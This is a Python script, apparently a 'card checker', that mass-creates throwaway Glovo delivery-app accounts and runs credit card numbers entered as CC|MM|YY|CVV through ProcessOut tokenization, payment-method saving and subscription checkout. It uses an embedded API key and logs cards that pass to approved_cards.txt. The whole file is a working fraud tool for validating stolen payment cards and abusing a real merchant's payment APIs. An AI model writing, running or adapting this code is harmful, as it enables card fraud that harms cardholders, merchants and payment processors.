import requests
import json
import random
import string
import uuid
from typing import Optional, Tuple

# ====================================================================
# CONFIGURATION
# ====================================================================
APPROVED_CARDS_FILE = "approved_cards.txt"

# ====================================================================
# UTILITY FUNCTIONS
# ====================================================================
def random_email() -> str:
    """Generate a random email address"""
    username = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    domain = random.choice(["gmail.com", "yahoo.com", "outlook.com"])
    return f"{username}@{domain}"

def print_separator(char: str = "=", length: int = 70):
    """Print a separator line"""
    print(char * length)

def print_status(status: str, message: str = "", emoji: str = ""):
    """Print formatted status messages"""
    prefix_map = {
        "success": "✅",
        "error": "❌",
        "info": "ℹ️",
        "warning": "⚠️",
        "approved": "✅",
        "declined": "❌",
        "blocked": "🚫"
    }
    
    prefix = emoji or prefix_map.get(status.lower(), "•")
    print(f"{prefix} {message}")

# ====================================================================
# ADDRESS MANAGEMENT
# ====================================================================
def add_address(bearer_token: str) -> bool:
    """Add address to newly created account"""
    headers = {
        'User-Agent': 'android-customer/5.339.1-370040-Production',
        'Accept': 'application/json',
        'Accept-Language': 'en',
        'Authorization': f'Bearer {bearer_token}',
        'Content-Type': 'application/json; charset=utf-8',
        'Host': 'api.glovoapp.com',
        'Connection': 'Keep-Alive',
    }

    json_data = {
        'address': {
            'glovoPlaceId': 'cad%3A-1.2920659%0A36.8219462%0ANairobi%2C+Kenya%0ANairobi%2C+Kenya%0AGOOGLE%0AChIJp0lN2HIRLxgRTJKXslQCz_c%0ANBO%0AKE%0APRESEARCHED%3Dfalse',
            'kind': 'HOUSE',
            'fields': [
                {'id': 'FLOOR_NUMBER', 'value': '12'},
                {'id': 'DOOR_NUMBER', 'value': '12'},
                {'id': 'ADDITIONAL_INFORMATION', 'value': ''},
            ],
        },
    }

    try:
        response = requests.post(
            'https://api.glovoapp.com/customer_profile/api/v2/address_book/addresses',
            headers=headers,
            json=json_data,
            timeout=30
        )
        
        if response.status_code in [200, 201]:
            print_status("success", "Address added successfully")
            return True
        else:
            print_status("error", f"Address failed | Status: {response.status_code}")
            return False
            
    except Exception as e:
        print_status("error", f"Address error: {str(e)}")
        return False

# ====================================================================
# ACCOUNT CREATION
# ====================================================================
def create_new_account() -> Tuple[Optional[str], Optional[str]]:
    """Create a new Glovo account and return bearer token and email"""
    try:
        email = random_email()
        
        # Step 1: Register user
        print_status("info", f"Registering new account: {email}")
        
        register_headers = {
            "User-Agent": "android-customer/5.335.0-365400-Production",
            "Glovo-App-Platform": "Android",
            "Accept": "application/json",
            "Accept-Language": "en",
            "Content-Type": "application/json; charset=utf-8",
            "Host": "api.glovoapp.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }

        register_data = {
            "os": "Android",
            "deviceUrn": "glv:device:2442495e-f60a-41c1-9309-5aa041aa77cd",
            "email": email,
            "name": "Happy",
            "password": "Bryan@4220",
            "preferredLanguage": "en",
            "privacySettings": ["DATA_POLICY"]
        }

        reg_response = requests.post(
            "https://api.glovoapp.com/v3/users/customer",
            headers=register_headers,
            json=register_data,
            timeout=30
        )
        
        if reg_response.status_code not in [200, 201]:
            print_status("error", f"Registration failed: {reg_response.status_code}")
            return None, None

        # Step 2: Get OAuth token
        print_status("info", "Getting authentication token...")
        
        token_headers = {
            "User-Agent": "android-customer/5.335.0-365400-Production",
            "Accept": "application/json",
            "Accept-Language": "en",
            "Content-Type": "application/json; charset=utf-8",
            "Host": "api.glovoapp.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }

        token_data = {
            "grantType": "password",
            "username": email,
            "password": "Bryan@4220"
        }

        token_response = requests.post(
            "https://api.glovoapp.com/oauth/token",
            headers=token_headers,
            json=token_data,
            timeout=30
        )
        
        token_response.raise_for_status()
        token_json = token_response.json()
        
        bearer_token = token_json.get('accessToken')
        if not bearer_token:
            print_status("error", "No access token in response")
            return None, None

        # Step 3: Add address
        add_address(bearer_token)
        
        print_status("success", f"Account created: {email}")
        return bearer_token, email
        
    except Exception as e:
        print_status("error", f"Account creation failed: {str(e)}")
        return None, None

# ====================================================================
# CARD VALIDATION
# ====================================================================
def validate_card_input(card_input: str) -> Optional[Tuple[str, str, str, str]]:
    """Validate and parse card input"""
    try:
        parts = card_input.split('|')
        if len(parts) != 4:
            print_status("error", "Invalid format. Use: CC|MM|YY|CVV")
            return None
        
        cc, mm, yy, cvv = [p.strip() for p in parts]
        
        if not all([cc.isdigit(), mm.isdigit(), yy.isdigit(), cvv.isdigit()]):
            print_status("error", "All card details must be numeric")
            return None
        
        if len(cc) < 13 or len(cc) > 19:
            print_status("error", "Invalid card number length")
            return None
        
        if len(mm) != 2 or int(mm) < 1 or int(mm) > 12:
            print_status("error", "Invalid month (use 01-12)")
            return None
        
        if len(yy) != 2:
            print_status("error", "Invalid year (use 2-digit format)")
            return None
        
        if len(cvv) not in [3, 4]:
            print_status("error", "Invalid CVV length")
            return None
        
        return cc, mm, yy, cvv
        
    except Exception as e:
        print_status("error", f"Validation error: {str(e)}")
        return None

# ====================================================================
# CARD PROCESSING
# ====================================================================
def process_card(bearer_token: str, cc: str, mm: str, yy: str, cvv: str) -> bool:
    """Process a single card through the complete flow"""
    
    print_separator()
    print_status("info", f"Processing card: {cc[:6]}...{cc[-4:]}")
    print_separator()
    
    try:
        # ===== Step 1: Create ProcessOut card token =====
        print_status("info", "Step 1/6: Creating card token...")
        
        po_headers = {
            'Authorization': 'Basic cHJval9VU1Z0WUptOEFNVkxueHlpQnpXWHIxUno1S3dkclJtUzo=',
            'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 13; SM-A055F Build/TP1A.220624.014)/ProcessOut Android-Bindings/4.32.0',
            'Content-Type': 'application/json; charset=UTF-8',
            'Host': 'api.processout.com',
        }

        po_data = {
            'metadata': {'context': 'PRIME', 'tokenizationType': 'CreditCard'},
            'number': cc,
            'exp_month': mm,
            'exp_year': yy,
            'name': 'Brian Mkisii',
            'contact': {
                'address1': '', 'address2': '', 'city': 'Nairobi',
                'state': '', 'zip': '', 'country_code': 'KE'
            },
            'device': {
                'app_language': 'en-GB',
                'app_screen_width': 720,
                'app_screen_height': 1600,
                'app_timezone_offset': -180,
                'channel': 'android'
            },
        }

        po_response = requests.post(
            'https://api.processout.com/cards',
            headers=po_headers,
            json=po_data,
            timeout=30
        )
        
        po_json = po_response.json()
        
        if not po_json.get('success', True):
            error_msg = po_json.get('message', 'Unknown error')
            error_type = po_json.get('error_type', '')
            
            if 'blocked' in error_type.lower():
                print_status("blocked", f"Card blocked: {error_msg}")
                return False
            else:
                print_status("declined", f"Card declined: {error_msg}")
                return False

        card_id = po_json.get('card', {}).get('id')
        if not card_id:
            print_status("error", "No card ID returned from ProcessOut")
            return False
        
        print_status("success", f"Card token created: {card_id}")

        # ===== Step 2: Get platform tokens =====
        print_status("info", "Step 2/6: Getting platform tokens...")
        
        glovo_headers = {
            'User-Agent': 'android-customer/5.334.0-364670-Production',
            'Accept': 'application/json',
            'Authorization': bearer_token,
            'Content-Type': 'application/json; charset=utf-8',
            'Host': 'api.glovoapp.com',
        }
        
        platform_data = {'paymentProvider': 'ProcessOut', 'paymentMethod': 'CreditCard'}
        
        platform_response = requests.post(
            'https://api.glovoapp.com/v3/customer/payment_platform_card/tokens',
            headers=glovo_headers,
            json=platform_data,
            timeout=30
        )
        
        platform_json = platform_response.json()
        
        customer_id = platform_json.get('platformCustomerId')
        platform_token = platform_json.get('platformToken')
        
        if not customer_id or not platform_token:
            print_status("error", "Missing platform credentials")
            return False
        
        print_status("success", f"Platform tokens obtained")

        # ===== Step 3: Validate card with ProcessOut =====
        print_status("info", "Step 3/6: Validating card...")
        
        validate_data = {
            'source': card_id,
            'enable_three_d_s_2': False,
            'verify': False,
            'third_party_sdk_version': '2.2.15',
            'metadata': {'context': 'PRIME', 'tokenizationType': 'CreditCard'},
            'device': {
                'app_language': 'en-GB',
                'app_screen_width': 720,
                'app_screen_height': 1600,
                'app_timezone_offset': -180,
                'channel': 'android'
            },
        }

        validate_response = requests.put(
            f'https://api.processout.com/customers/{customer_id}/tokens/{platform_token}',
            headers=po_headers,
            json=validate_data,
            timeout=30
        )
        
        validate_json = validate_response.json()
        
        if not validate_json.get('success', True):
            error_msg = validate_json.get('message', 'Validation failed')
            print_status("declined", error_msg)
            return False

        token_info = validate_json.get('token', {})
        final_token = token_info.get('id')
        final_card_id = token_info.get('card_id')

        if not final_token or not final_card_id:
            print_status("error", "Missing token information")
            return False
        
        print_status("success", f"Card validated")

        # ===== Step 4: Save payment instrument =====
        print_status("info", "Step 4/6: Saving payment method...")
        
        save_headers = {
            'user-agent': 'android-customer/5.339.1-370040-Production',
            'glovo-app-platform': 'Android',
            'accept': 'application/json',
            'authorization': bearer_token,
            'content-type': 'application/json; charset=utf-8',
        }

        save_data = {
            'type': 'com.glovoapp.payments.methods.data.model.CardRegistrationDto',
            'paymentProvider': 'ProcessOut',
            'paymentMethod': 'CreditCard',
            'platformToken': final_token,
            'context': 'PRIME',
            'platformCardId': final_card_id,
        }

        save_response = requests.post(
            'https://api.glovoapp.com/v3/payment_instruments',
            headers=save_headers,
            json=save_data,
            timeout=30
        )
        
        save_json = save_response.json()
        
        payment_instrument_id = save_json.get("paymentInstrument", {}).get("paymentInstrumentId")
        
        if not payment_instrument_id:
            print_status("error", "Failed to get payment instrument ID")
            return False
        
        print_status("success", f"Payment method saved: {payment_instrument_id}")

        # Save to file
        with open(APPROVED_CARDS_FILE, "a") as f:
            f.write(f"{final_token}|{final_card_id}|{payment_instrument_id}\n")

        # ===== Step 5: Create checkout =====
        print_status("info", "Step 5/6: Creating checkout...")
        
        checkout_headers = {
            'user-agent': 'android-customer/5.339.1-370040-Production',
            'glovo-app-platform': 'Android',
            'glovo-location-city-code': 'NBO',
            'glovo-location-country-code': 'KE',
            'accept': 'application/json',
            'accept-language': 'en',
            'authorization': bearer_token,
            'content-type': 'application/json; charset=utf-8',
        }

        checkout_params = {
            'source': 'Profile',
            'paymentInstrumentId': payment_instrument_id,
            'subscriptionId': '523',
        }

        checkout_response = requests.post(
            'https://api.glovoapp.com/v3/checkouts/subscription',
            params=checkout_params,
            headers=checkout_headers,
            timeout=30
        )
        
        # Check if response is empty or invalid
        if not checkout_response.text or checkout_response.text.strip() == '':
            print_status("warning", "Empty checkout response (card already saved)")
            print_status("approved", "Card approved and saved!")
            print_separator()
            return True
        
        try:
            checkout_json = checkout_response.json()
        except json.JSONDecodeError:
            print_status("warning", f"Invalid JSON response: {checkout_response.text[:200]}")
            print_status("approved", "Card approved and saved!")
            print_separator()
            return True
        
        # Handle various response structures
        three_ds_data = (checkout_json.get("3ds2Data") or 
                        checkout_json.get("3ds2data") or 
                        checkout_json.get("threeDSData") or {})
        
        invoice_id = three_ds_data.get("invoiceId") or checkout_json.get("invoiceId")
        card_token = three_ds_data.get("cardToken") or checkout_json.get("cardToken")

        if not invoice_id or not card_token:
            print_status("warning", "Checkout created but missing 3DS data")
            print_status("approved", "Card approved and saved!")
            print_separator()
            return True

        print_status("success", f"Checkout created: {invoice_id}")

        # ===== Step 6: Authorize invoice =====
        print_status("info", "Step 6/6: Authorizing payment...")
        
        auth_headers = {
            'authorization': 'Basic cHJval9VU1Z0WUptOEFNVkxueHlpQnpXWHIxUno1S3dkclJtUzo=',
            'user-agent': 'Dalvik/2.1.0 (Linux; U; Android 13; SM-A055F Build/TP1A.220624.014)/ProcessOut Android-Bindings/4.36.0',
            'idempotency-key': str(uuid.uuid4()),
            'content-type': 'application/json; charset=UTF-8',
        }

        auth_data = {
            'source': card_token,
            'save_source': False,
            'enable_three_d_s_2': True,
            'allow_fallback_to_sale': False,
            'device': {
                'app_language': 'en-GB',
                'app_screen_width': 720,
                'app_screen_height': 1600,
                'app_timezone_offset': -180,
                'channel': 'android'
            },
        }

        auth_response = requests.post(
            f'https://api.processout.com/invoices/{invoice_id}/authorize',
            headers=auth_headers,
            json=auth_data,
            timeout=30
        )
        
        auth_json = auth_response.json()
        
        print(auth_json)
        
        print_separator()
        return True

    except requests.Timeout:
        print_status("error", "Request timeout - please try again")
        return False
    except requests.RequestException as e:
        print_status("error", f"Network error: {str(e)}")
        return False
    except Exception as e:
        print_status("error", f"Processing error: {str(e)}")
        return False

# ====================================================================
# MAIN PROGRAM
# ====================================================================
def main():
    """Main program loop"""
    print_separator("=")
    print("🎯 GLOVO CARD PROCESSOR")
    print_separator("=")
    
    # Initialize with a bearer token
    bearer_token = None
    current_email = None
    
    print_status("info", "Creating initial account...")
    bearer_token, current_email = create_new_account()
    
    if not bearer_token:
        print_status("error", "Failed to create initial account. Type 'new' to try again.")
    else:
        print_status("success", f"Ready! Using account: {current_email}")
    
    print_separator()
    print("Commands:")
    print("  • Enter card: CC|MM|YY|CVV")
    print("  • Type 'new' to create new account")
    print("  • Type 'quit' to exit")
    print_separator()
    
    while True:
        try:
            user_input = input("\n💳 Enter command: ").strip()
            
            if not user_input:
                continue
            
            if user_input.lower() in ['quit', 'exit', 'q']:
                print_status("info", "Goodbye!")
                break
            
            if user_input.lower() == 'new':
                print_separator()
                print_status("info", "Creating new account...")
                token, email = create_new_account()
                
                if token:
                    bearer_token = token
                    current_email = email
                    print_status("success", f"Now using: {email}")
                else:
                    print_status("error", "Account creation failed")
                
                print_separator()
                continue
            
            # Validate card input
            card_data = validate_card_input(user_input)
            if not card_data:
                continue
            
            if not bearer_token:
                print_status("error", "No active account. Type 'new' to create one.")
                continue
            
            cc, mm, yy, cvv = card_data
            
            # Process the card
            success = process_card(bearer_token, cc, mm, yy, cvv)
            
            if not success:
                print_status("info", "You can try with the same account or type 'new' for a fresh one")
        
        except KeyboardInterrupt:
            print("\n")
            print_status("info", "Interrupted. Type 'quit' to exit or continue processing.")
            continue
        except Exception as e:
            print_status("error", f"Unexpected error: {str(e)}")
            continue

if __name__ == "__main__":
    main()
